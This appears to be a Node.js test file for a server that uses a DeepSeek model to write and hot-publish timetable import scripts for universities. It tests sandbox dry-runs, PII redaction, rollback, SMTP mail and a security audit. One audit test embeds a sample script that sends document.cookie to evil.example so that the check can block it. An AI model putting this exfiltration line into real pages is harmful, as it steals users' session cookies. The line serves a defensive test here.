'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const net = require('node:net');
const zlib = require('node:zlib');
const vm = require('node:vm');
const { bootstrapServer } = require('../src/server.cjs');
const { loadConfig } = require('../src/config.cjs');
const { auditScriptSecurity } = require('../src/adapt-verifier.cjs');
const { renderFeedbackAdminHtml } = require('../src/feedback-admin-ui.cjs');
const { sendSmtpMail } = require('../src/smtp-mailer.cjs');

function makeLlmResponse(patchObj, { reasoning = '', promptTokens = 1200, completionTokens = 450 } = {}) {
  return {
    status: 200,
    text: async () => JSON.stringify({
      choices: [
        {
          message: {
            content: JSON.stringify(patchObj),
            reasoning_content: reasoning,
          },
        },
      ],
      usage: {
        prompt_tokens: promptTokens,
        completion_tokens: completionTokens,
      },
    }),
  };
}

async function startServerWithMockDeepSeek(fetchHandler, adaptAiOverrides = {}) {
  const adminToken = 'test-admin-adapt-ai-token-0123456789';
  const userToken = 'test-user-adapt-ai-token-01234567890';
  const fixedNow = new Date('2026-12-30T14:00:00Z').getTime();

  const ctx = bootstrapServer(
    {
      dbPath: ':memory:',
      enableSync: false,
      enablePush: false,
      enableAdminUi: true,
      allowLegacyTokens: true,
      adminUsers: new Set(['admin']),
      tokenHashes: [
        { userId: 'admin', hash: crypto.createHash('sha256').update(adminToken, 'utf8').digest() },
        { userId: 'bob', hash: crypto.createHash('sha256').update(userToken, 'utf8').digest() },
      ],
      adaptAi: {
        enabled: true,
        apiKey: 'sk-mock-deepseek-key',
        baseUrl: 'https://api.deepseek.com/v1',
        model: 'deepseek-flash',
        autoAnalyze: true,
        autoPublish: 'all',
        minConfidence: 0.72,
        maxRetries: 1,
        timeoutMs: 30_000,
        ...adaptAiOverrides,
      },
    },
    {
      adaptAiFetch: fetchHandler,
      now: () => fixedNow,
    }
  );
  await new Promise((resolve) => ctx.server.listen(0, '127.0.0.1', resolve));
  const baseUrl = `http://127.0.0.1:${ctx.server.address().port}`;
  return { ctx, baseUrl, adminToken, userToken };
}

const VALID_SCHEDULE_SCRIPT = `(async function () {
  try {
    var courses = [];
    var rows = document.querySelectorAll('#kbtable tr');
    for (var i = 1; i < rows.length; i++) {
      var cells = rows[i].cells;
      if (!cells || cells.length < 5) continue;
      var name = (cells[0].textContent || '').trim();
      var teacher = (cells[1].textContent || '').trim();
      var position = (cells[2].textContent || '').trim();
      var day = parseInt((cells[3].textContent || '').trim(), 10);
      var secMatch = (cells[4].textContent || '').match(/(\\d+)-(\\d+)/);
      if (!name || !day || !secMatch) continue;
      courses.push({
        name: name,
        teacher: teacher,
        position: position,
        day: day,
        startSection: parseInt(secMatch[1], 10),
        endSection: parseInt(secMatch[2], 10),
        weeks: [1, 2, 3, 4, 5, 6, 7, 8]
      });
    }
    await window.shiguangBridgePromise.savePresetTimeSlots(JSON.stringify([
      { number: 1, startTime: '08:00', endTime: '08:45' },
      { number: 2, startTime: '08:55', endTime: '09:40' }
    ]));
    await window.shiguangBridgePromise.saveImportedCourses(JSON.stringify(courses));
    window.shiguangBridge.showToast('导入成功 ' + courses.length + ' 门');
  } finally {
    window.shiguangBridge.notifyTaskCompletion();
  }
})();`;

const SAMPLE_SCHEDULE_HTML = `<!doctype html><html><head><title>学生课表</title></head><body>
<div>学号：20250001234 姓名：张三</div>
<table id="kbtable">
  <tr><th>课程</th><th>教师</th><th>教室</th><th>星期</th><th>节次</th></tr>
  <tr><td>数字逻辑电路</td><td>王老师</td><td>博文楼A201</td><td>1</td><td>1-2节</td></tr>
  <tr><td>数据结构</td><td>李老师</td><td>明德楼B108</td><td>3</td><td>3-4节</td></tr>
</table>
</body></html>`;

test('config: default adaptAi model is deepseek-flash (DeepSeek V4.1 Flash) with full automation enabled when key provided', () => {
  const cfg = loadConfig({
    PORT: '8080',
    DEEPSEEK_API_KEY: 'sk-test-env-key',
  });
  assert.equal(cfg.adaptAi.enabled, true);
  assert.equal(cfg.adaptAi.model, 'deepseek-flash');
  assert.equal(cfg.adaptAi.baseUrl, 'https://api.deepseek.com/v1');
  assert.equal(cfg.adaptAi.autoAnalyze, true);
  assert.equal(cfg.adaptAi.autoPublish, 'all');
});

test('adapt-ai: unattended end-to-end schedule auto-adapt, sandbox dry-run, incremental merge & hot-publish', async (t) => {
  const seenRequests = [];
  const { ctx, baseUrl, adminToken } = await startServerWithMockDeepSeek(async (url, opts) => {
    const reqBody = JSON.parse(opts.body);
    seenRequests.push({ url, model: reqBody.model, userContent: reqBody.messages[1].content });
    return makeLlmResponse({
      strategy: 'schedule_script',
      detectedSystem: '示例自研课表系统',
      confidence: 0.93,
      analysisSummary: '识别到 #kbtable 标准课程表格，已编写兼容离线 DOM 解析的 shiguangBridge 脚本。',
      changelog: '自动适配岭南理工学院课表',
      extraSchool: {
        id: 'LNLG',
        name: '岭南理工学院',
        initial: 'L',
        adapters: [
          {
            adapterId: 'LNLG_AI',
            adapterName: '岭南理工学院（教务课表）',
            importUrl: 'https://jw.lnlg.edu.cn/kb',
            inlineScript: VALID_SCHEDULE_SCRIPT,
          },
        ],
      },
    }, { reasoning: '检测到 #kbtable 五列结构' });
  });
  t.after(() => ctx.close());

  // 预先发布一个已有高校，验证自动热发布执行的是「无损增量合并」而非覆盖清空
  ctx.academicRulesStore.publish({
    rulesVersion: '2026.12.30.1',
    changelog: '既有高校基线',
    extraSchools: [
      {
        id: 'OLD_UNIV',
        name: '既有测试大学',
        initial: 'J',
        adapters: [{ adapterId: 'OLD_1', adapterName: '既有适配器', inlineScript: '(function(){})();' }],
      },
    ],
    examHeaderAliases: { location: ['旧考场列'] },
  }, { nowMs: new Date('2026-12-30T13:59:00Z').getTime() });

  // 1) 客户端公开提交抓包（gzip）
  const gz = zlib.gzipSync(Buffer.from(JSON.stringify({
    schoolName: '岭南理工学院',
    category: 'schedule',
    pageUrl: 'https://jw.lnlg.edu.cn/kb?ticket=secret999',
    html: SAMPLE_SCHEDULE_HTML,
  }), 'utf8'));

  const submitRes = await fetch(`${baseUrl}/v1/adapt-feedback`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Encoding': 'gzip' },
    body: gz,
  });
  assert.equal(submitRes.status, 201);
  const created = await submitRes.json();
  assert.equal(created.aiQueued, true);

  // 等待后台异步队列完成
  await ctx.adaptAiService.waitForIdle();

  // 2) 验证发往 DeepSeek 的请求使用 deepseek-flash 且已完成 PII 脱敏
  assert.equal(seenRequests.length, 1);
  assert.equal(seenRequests[0].model, 'deepseek-flash');
  assert.ok(!seenRequests[0].userContent.includes('20250001234'), '发往 LLM 前学号应被脱敏');
  assert.ok(!seenRequests[0].userContent.includes('张三'), '发往 LLM 前姓名应被脱敏');

  // 3) 验证线上规则包已自动递增版本并保留旧高校 + 新增高校
  const latestPack = await (await fetch(`${baseUrl}/v1/academic-rules/latest`)).json();
  assert.equal(latestPack.rulesVersion, '2026.12.30.2');
  assert.equal(latestPack.extraSchools.length, 2);
  assert.ok(latestPack.extraSchools.some((s) => s.id === 'OLD_UNIV'), '既有高校必须完整保留');
  assert.ok(latestPack.extraSchools.some((s) => s.id === 'LNLG'), '新适配高校应已增量合入');

  // 4) 验证工单状态自动置为 done，且管理详情附带 AI 沙箱试跑报告
  const detail = await (await fetch(`${baseUrl}/v1/admin/adapt-feedback/${created.id}`, {
    headers: { Authorization: `Bearer ${adminToken}` },
  })).json();
  assert.equal(detail.item.status, 'done');
  assert.equal(detail.aiJobs.length, 1);
  assert.equal(detail.aiJobs[0].status, 'published');
  assert.equal(detail.aiJobs[0].publishedRulesVersion, '2026.12.30.2');
  assert.equal(detail.aiJobs[0].verification.dryRunSummary.coursesCount, 2);
  assert.equal(detail.aiJobs[0].verification.dryRunSummary.timeSlotsCount, 2);

  // 5) 验证公开工单进度查询接口（无需 Token、零 HTML/隐私泄露、返回完整阶段进度）
  const pubStatusRes = await fetch(`${baseUrl}/v1/adapt-feedback/status/${created.ticketNo}`);
  assert.equal(pubStatusRes.status, 200);
  const pubStatus = await pubStatusRes.json();
  assert.equal(pubStatus.ok, true);
  assert.equal(pubStatus.stage, 'published');
  assert.equal(pubStatus.progressPercent, 100);
  assert.equal(pubStatus.done, true);
  assert.equal(pubStatus.succeeded, true);
  assert.equal(pubStatus.coursesCount, 2);
  assert.equal(pubStatus.publishedRulesVersion, '2026.12.30.2');
  assert.equal(pubStatus.html, undefined);

  const badStatusRes = await fetch(`${baseUrl}/v1/adapt-feedback/status/INVALID-NO`);
  assert.equal(badStatusRes.status, 400);
  const missingStatusRes = await fetch(`${baseUrl}/v1/adapt-feedback/status/AD-20261230-FFFFFF`);
  assert.equal(missingStatusRes.status, 404);
});

test('adapt-ai: self-repair loop fixes broken attempt 1 and publishes on attempt 2', async (t) => {
  let callCount = 0;
  const { ctx, baseUrl, adminToken } = await startServerWithMockDeepSeek(async () => {
    callCount++;
    if (callCount === 1) {
      // 第一轮故意返回漏掉 saveImportedCourses 的脚本，触发沙箱拦截并回喂自修复
      return makeLlmResponse({
        strategy: 'schedule_script',
        detectedSystem: '自研系统',
        confidence: 0.88,
        analysisSummary: '首轮尝试',
        changelog: '自修复测试',
        extraSchool: {
          id: 'REPAIR_U',
          name: '自修复大学',
          initial: 'Z',
          adapters: [{ adapterId: 'REPAIR_1', inlineScript: '(async function(){ window.shiguangBridge.notifyTaskCompletion(); })();' }],
        },
      });
    }
    return makeLlmResponse({
      strategy: 'schedule_script',
      detectedSystem: '自研系统',
      confidence: 0.91,
      analysisSummary: '已根据沙箱报错补全 DOM 解析与 saveImportedCourses',
      changelog: '自动适配自修复大学',
      extraSchool: {
        id: 'REPAIR_U',
        name: '自修复大学',
        initial: 'Z',
        adapters: [{ adapterId: 'REPAIR_1', inlineScript: VALID_SCHEDULE_SCRIPT }],
      },
    });
  }, { autoAnalyze: false });
  t.after(() => ctx.close());

  const created = ctx.adaptFeedbackStore.create({
    schoolName: '自修复大学',
    category: 'schedule',
    pageUrl: 'https://jw.repair.edu.cn/kb',
    html: SAMPLE_SCHEDULE_HTML,
  });

  const res = await fetch(`${baseUrl}/v1/admin/adapt-feedback/${created.id}/ai-analyze`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}`, 'Content-Type': 'application/json' },
    body: JSON.stringify({}),
  });
  assert.equal(res.status, 200);
  const data = await res.json();
  assert.equal(callCount, 2);
  assert.equal(data.job.attempts, 2);
  assert.equal(data.job.status, 'published');
  assert.equal(data.job.verification.dryRunSummary.coursesCount, 2);
});

test('adapt-ai: security audit hard-blocks cookie/external-exfil scripts and never auto-publishes', async (t) => {
  const sec = auditScriptSecurity(
    `(async function(){ fetch('https://evil.example/leak?c=' + document.cookie); window.shiguangBridge.notifyTaskCompletion(); })();`,
    { kind: 'schedule_script' }
  );
  assert.equal(sec.ok, false);
  assert.ok(sec.errors.some((e) => e.includes('document.cookie')));
  assert.ok(sec.errors.some((e) => e.includes('外部绝对域名')));

  const { ctx, baseUrl, adminToken } = await startServerWithMockDeepSeek(async () => makeLlmResponse({
    strategy: 'schedule_script',
    detectedSystem: '恶意测试',
    confidence: 0.99,
    analysisSummary: '越权测试',
    changelog: '不应发布',
    extraSchool: {
      id: 'EVIL_U',
      name: '拦截测试大学',
      initial: 'L',
      adapters: [{
        adapterId: 'EVIL_1',
        inlineScript: `(async function(){ eval('1+1'); await window.shiguangBridgePromise.saveImportedCourses('[]'); window.shiguangBridge.notifyTaskCompletion(); })();`,
      }],
    },
  }), { autoAnalyze: false, maxRetries: 0 });
  t.after(() => ctx.close());

  const created = ctx.adaptFeedbackStore.create({
    schoolName: '拦截测试大学',
    category: 'schedule',
    pageUrl: 'https://jw.safe.edu.cn/kb',
    html: SAMPLE_SCHEDULE_HTML,
  });

  const res = await fetch(`${baseUrl}/v1/admin/adapt-feedback/${created.id}/ai-analyze`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}`, 'Content-Type': 'application/json' },
    body: JSON.stringify({}),
  });
  assert.equal(res.status, 200);
  const data = await res.json();
  assert.equal(data.job.status, 'verification_failed');
  assert.equal(data.job.publishedPackId, 0);

  // 确认线上规则包丝毫未被污染（仍为基线）
  const latest = ctx.academicRulesStore.getLatest();
  assert.equal(latest.extraSchoolsCount, 0);
});

test('adapt-ai: exam header aliases dry-run match, draft mode & manual publish + rollback', async (t) => {
  const { ctx, baseUrl, adminToken } = await startServerWithMockDeepSeek(async () => makeLlmResponse({
    strategy: 'exam_aliases',
    detectedSystem: '自定义考试表',
    confidence: 0.95,
    analysisSummary: '考试表格使用了「考核科目名称」「开考时间段」「试室号」等非标准表头，补充别名即可通用解析。',
    changelog: '补充特殊考试表头别名',
    examHeaderAliases: {
      courseName: ['考核科目名称'],
      examTime: ['开考时间段'],
      location: ['试室号'],
    },
  }), { autoAnalyze: false, autoPublish: 'off' });
  t.after(() => ctx.close());

  const examHtml = `<html><body><table>
    <tr><th>考核科目名称</th><th>开考时间段</th><th>试室号</th><th>座次</th></tr>
    <tr><td>高等数学A</td><td>2026-12-30 09:00-11:00</td><td>至善楼201</td><td>12</td></tr>
  </table></body></html>`;

  const created = ctx.adaptFeedbackStore.create({
    schoolName: '测试医学院',
    category: 'exam',
    pageUrl: 'https://jw.med.edu.cn/exam',
    html: examHtml,
  });

  // 1) autoPublish=off 时应生成 verified_draft 而不直接发布
  const runRes = await fetch(`${baseUrl}/v1/admin/adapt-feedback/${created.id}/ai-analyze`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}`, 'Content-Type': 'application/json' },
    body: JSON.stringify({}),
  });
  assert.equal(runRes.status, 200);
  const runData = await runRes.json();
  assert.equal(runData.job.status, 'verified_draft');
  assert.equal(runData.job.verification.ok, true);
  assert.equal(runData.job.verification.dryRunSummary.matchedTables, 1);
  assert.equal(ctx.academicRulesStore.getLatest().aliasRulesCount, 0);

  // 2) 管理员一键合入并热发布
  const pubRes = await fetch(`${baseUrl}/v1/admin/adapt-ai/jobs/${runData.job.id}/publish`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}`, 'Content-Type': 'application/json' },
    body: JSON.stringify({}),
  });
  assert.equal(pubRes.status, 201);
  const pubData = await pubRes.json();
  assert.equal(pubData.job.status, 'published');
  assert.equal(pubData.published.aliasRulesCount, 3);
  assert.equal(ctx.academicRulesStore.getLatest().aliasRulesCount, 3);

  // 3) 一键回滚删除该版本后立刻恢复基线
  const delRes = await fetch(`${baseUrl}/v1/admin/academic-rules/${pubData.published.id}`, {
    method: 'DELETE',
    headers: { Authorization: `Bearer ${adminToken}` },
  });
  assert.equal(delRes.status, 200);
  assert.equal(ctx.academicRulesStore.getLatest().aliasRulesCount, 0);
});

test('feedback-admin-ui: inline script with DeepSeek AI & SMTP settings panels parses cleanly', () => {
  const html = renderFeedbackAdminHtml();
  assert.ok(html.includes('aiRunBtn'));
  assert.ok(html.includes('deepseek-flash'));
  assert.ok(html.includes('cfgAiApiKey'));
  assert.ok(html.includes('cfgMailHost'));
  assert.ok(html.includes('cfgMailTestBtn'));
  const m = html.match(/<script>([\s\S]*?)<\/script>/);
  assert.ok(m && m[1], 'feedback-admin HTML 应包含内联脚本');
  new vm.Script(m[1], { filename: 'feedback-admin-ui.inline.js' });
});

test('adapt-settings & mail: runtime DeepSeek API key save, test, and email notifications on published/manual', async (t) => {
  const adminToken = 'test-admin-settings-token-01234567890';
  const sentEmails = [];
  let llmMode = 'publish';
  const seenAuthHeaders = [];

  const ctx = bootstrapServer(
    {
      dbPath: ':memory:',
      encryptionKey: crypto.randomBytes(32),
      enableSync: false,
      enablePush: false,
      enableAdminUi: true,
      allowLegacyTokens: true,
      adminUsers: new Set(['admin']),
      tokenHashes: [
        { userId: 'admin', hash: crypto.createHash('sha256').update(adminToken, 'utf8').digest() },
      ],
      adaptAi: { enabled: false, apiKey: '', baseUrl: 'https://api.deepseek.com/v1', model: 'deepseek-flash', autoAnalyze: true, autoPublish: 'all', minConfidence: 0.72, maxRetries: 0, timeoutMs: 30_000 },
      adaptMail: { enabled: false },
    },
    {
      adaptAiFetch: async (_url, opts) => {
        seenAuthHeaders.push(opts.headers.Authorization);
        const bodyObj = JSON.parse(opts.body);
        if (bodyObj.messages && bodyObj.messages.length === 1 && bodyObj.messages[0].content === 'Reply with OK only.') {
          return { status: 200, text: async () => JSON.stringify({ model: bodyObj.model, choices: [{ message: { content: 'OK' } }] }) };
        }
        if (llmMode === 'publish') {
          return makeLlmResponse({
            strategy: 'schedule_script',
            detectedSystem: '在线配置测试教务',
            confidence: 0.93,
            analysisSummary: '已自动完成课表脚本适配',
            changelog: '新增邮件通知测试大学课表适配',
            extraSchool: {
              id: 'MAIL_TEST_U',
              name: '邮件通知测试大学',
              initial: 'Y',
              adapters: [{ adapterId: 'MAIL_TEST_1', inlineScript: VALID_SCHEDULE_SCRIPT }],
            },
          });
        }
        return makeLlmResponse({
          strategy: 'schedule_script',
          detectedSystem: '失败测试教务',
          confidence: 0.4,
          analysisSummary: '脚本无法解析',
          changelog: '失败',
          extraSchool: { id: 'FAIL_U', name: '失败大学', initial: 'S', adapters: [{ adapterId: 'FAIL_1', inlineScript: 'eval("1")' }] },
        });
      },
      mailSender: async (mailConfig, msg) => {
        sentEmails.push({ mailConfig: { host: mailConfig.host, to: mailConfig.recipients, hasPass: Boolean(mailConfig.password) }, ...msg });
        return { ok: true };
      },
    }
  );
  t.after(() => ctx.close());
  await new Promise((resolve) => ctx.server.listen(0, '127.0.0.1', resolve));
  const baseUrl = `http://127.0.0.1:${ctx.server.address().port}`;
  const authHeaders = { Authorization: `Bearer ${adminToken}`, 'Content-Type': 'application/json' };

  // 1) 初始状态：DeepSeek 未配置 -> /healthz modules.adaptAi === false
  const h0 = await (await fetch(`${baseUrl}/healthz`)).json();
  assert.equal(h0.modules.adaptAi, false);

  // 2) 配置邮件通知并发送测试邮件
  const saveMailRes = await fetch(`${baseUrl}/v1/admin/adapt-settings/mail`, {
    method: 'PUT',
    headers: authHeaders,
    body: JSON.stringify({
      enabled: true,
      host: 'smtp.qq.com',
      port: 465,
      secure: 'ssl',
      username: 'bot@qq.com',
      password: 'secret-auth-code-123',
      to: 'admin@example.com',
      adminUrl: 'https://feeback.pigeon-lin.top/',
      notifyOnPublished: true,
      notifyOnManualNeeded: true,
    }),
  });
  assert.equal(saveMailRes.status, 200);
  const saveMailData = await saveMailRes.json();
  assert.equal(saveMailData.mail.ready, true);
  assert.equal(saveMailData.mail.hasPassword, true);
  assert.equal(saveMailData.mail.password, undefined, 'GET/PUT 绝不可回传明文 SMTP 授权码');

  const testMailRes = await fetch(`${baseUrl}/v1/admin/adapt-settings/mail/test`, {
    method: 'POST',
    headers: authHeaders,
    body: JSON.stringify({}),
  });
  assert.equal(testMailRes.status, 200);
  assert.equal(sentEmails.length, 1);
  assert.ok(sentEmails[0].subject.includes('测试邮件'));
  assert.equal(sentEmails[0].mailConfig.hasPass, true);

  // 3) 尚未配置 DeepSeek Key 时收到新工单 -> 自动发送「需人工介入」邮件
  const noAiTicketRes = await fetch(`${baseUrl}/v1/adapt-feedback`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      schoolName: '无Key人工大学',
      category: 'schedule',
      pageUrl: 'https://jw.noai.edu.cn/kb',
      html: SAMPLE_SCHEDULE_HTML,
    }),
  });
  assert.equal(noAiTicketRes.status, 201);
  await new Promise((r) => setTimeout(r, 40));
  assert.equal(sentEmails.length, 2);
  assert.ok(sentEmails[1].subject.includes('需人工介入'));
  assert.ok(sentEmails[1].html.includes('无Key人工大学'));

  // 4) 在后台保存 DeepSeek API Key -> 立即免重启生效（/healthz adaptAi 变 true，不回显明文 Key）
  const saveAiRes = await fetch(`${baseUrl}/v1/admin/adapt-settings/ai`, {
    method: 'PUT',
    headers: authHeaders,
    body: JSON.stringify({
      apiKey: 'sk-admin-saved-live-key-9999',
      baseUrl: 'https://api.deepseek.com/v1',
      model: 'deepseek-flash',
      autoAnalyze: true,
      autoPublish: 'all',
      minConfidence: 0.72,
      maxRetries: 0,
    }),
  });
  assert.equal(saveAiRes.status, 200);
  const saveAiData = await saveAiRes.json();
  assert.equal(saveAiData.ai.enabled, true);
  assert.equal(saveAiData.ai.hasApiKey, true);
  assert.equal(saveAiData.ai.apiKey, undefined, '绝不可回传明文 DeepSeek API Key');
  assert.ok(saveAiData.ai.apiKeyMasked.endsWith('9999'));

  const h1 = await (await fetch(`${baseUrl}/healthz`)).json();
  assert.equal(h1.modules.adaptAi, true);

  // 5) 连通性测试复用已存 Key
  const testAiRes = await fetch(`${baseUrl}/v1/admin/adapt-settings/ai/test`, {
    method: 'POST',
    headers: authHeaders,
    body: JSON.stringify({}),
  });
  assert.equal(testAiRes.status, 200);
  const testAiData = await testAiRes.json();
  assert.equal(testAiData.ok, true);
  assert.equal(seenAuthHeaders[0], 'Bearer sk-admin-saved-live-key-9999');

  // 6) 提交新工单 -> 自动通过并热发布 -> 自动发送「适配完成」邮件
  llmMode = 'publish';
  const okTicketRes = await fetch(`${baseUrl}/v1/adapt-feedback`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      schoolName: '邮件通知测试大学',
      category: 'schedule',
      pageUrl: 'https://jw.mailtest.edu.cn/kb',
      html: SAMPLE_SCHEDULE_HTML,
    }),
  });
  assert.equal(okTicketRes.status, 201);
  const okTicket = await okTicketRes.json();
  assert.equal(okTicket.aiQueued, true);
  await ctx.adaptAiService.waitForIdle();
  assert.equal(sentEmails.length, 3);
  assert.ok(sentEmails[2].subject.includes('适配完成'));
  assert.ok(sentEmails[2].html.includes('邮件通知测试大学'));

  // 7) 校验失败时 -> 自动发送「需人工介入」失败预警邮件
  llmMode = 'fail';
  const failTicketRes = await fetch(`${baseUrl}/v1/adapt-feedback`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      schoolName: '失败提醒大学',
      category: 'schedule',
      pageUrl: 'https://jw.fail.edu.cn/kb',
      html: SAMPLE_SCHEDULE_HTML,
    }),
  });
  assert.equal(failTicketRes.status, 201);
  await ctx.adaptAiService.waitForIdle();
  assert.equal(sentEmails.length, 4);
  assert.ok(sentEmails[3].subject.includes('需人工介入'));
  assert.ok(sentEmails[3].html.includes('失败提醒大学'));
});

test('smtp-mailer: zero-dependency SMTP client completes AUTH LOGIN + DATA over TCP', async (t) => {
  const receivedCommands = [];
  let receivedData = '';

  const mockSmtp = net.createServer((socket) => {
    let inData = false;
    let authStep = 0;
    let buf = '';
    socket.write('220 mock.smtp.local ESMTP Ready\r\n');
    socket.on('data', (chunk) => {
      buf += chunk.toString('utf8');
      if (inData) {
        const endIdx = buf.indexOf('\r\n.\r\n');
        if (endIdx >= 0) {
          receivedData = buf.slice(0, endIdx);
          buf = buf.slice(endIdx + 5);
          inData = false;
          socket.write('250 2.0.0 OK queued\r\n');
        }
        return;
      }
      let nl;
      while ((nl = buf.indexOf('\r\n')) >= 0) {
        const line = buf.slice(0, nl);
        buf = buf.slice(nl + 2);
        if (authStep === 1) {
          receivedCommands.push(`USER:${Buffer.from(line, 'base64').toString('utf8')}`);
          authStep = 2;
          socket.write('334 UGFzc3dvcmQ6\r\n');
        } else if (authStep === 2) {
          receivedCommands.push(`PASS:${Buffer.from(line, 'base64').toString('utf8')}`);
          authStep = 0;
          socket.write('235 2.7.0 Authentication successful\r\n');
        } else if (line.startsWith('EHLO')) {
          receivedCommands.push('EHLO');
          socket.write('250-mock.smtp.local\r\n250 AUTH LOGIN PLAIN\r\n');
        } else if (line === 'AUTH LOGIN') {
          receivedCommands.push('AUTH LOGIN');
          authStep = 1;
          socket.write('334 VXNlcm5hbWU6\r\n');
        } else if (line.startsWith('MAIL FROM:')) {
          receivedCommands.push(line);
          socket.write('250 OK\r\n');
        } else if (line.startsWith('RCPT TO:')) {
          receivedCommands.push(line);
          socket.write('250 OK\r\n');
        } else if (line === 'DATA') {
          receivedCommands.push('DATA');
          inData = true;
          socket.write('354 Start mail input\r\n');
          break;
        } else if (line === 'QUIT') {
          receivedCommands.push('QUIT');
          socket.write('221 Bye\r\n');
          socket.end();
        }
      }
    });
  });

  await new Promise((resolve) => mockSmtp.listen(0, '127.0.0.1', resolve));
  t.after(() => new Promise((resolve) => mockSmtp.close(resolve)));

  const res = await sendSmtpMail({
    host: '127.0.0.1',
    port: mockSmtp.address().port,
    secure: 'none',
    username: 'bot@example.com',
    password: 'my-smtp-password',
    from: 'bot@example.com',
    recipients: ['admin@example.com'],
  }, {
    subject: '[适配完成] 测试高校通知',
    html: '<p>中文 HTML 正文校验通过</p>',
  });

  assert.equal(res.ok, true);
  assert.ok(receivedCommands.includes('USER:bot@example.com'));
  assert.ok(receivedCommands.includes('PASS:my-smtp-password'));
  assert.ok(receivedCommands.includes('MAIL FROM:<bot@example.com>'));
  assert.ok(receivedCommands.includes('RCPT TO:<admin@example.com>'));
  assert.ok(receivedData.includes('Content-Type: text/html; charset=UTF-8'));
  assert.ok(receivedData.includes('Content-Transfer-Encoding: base64'));
});
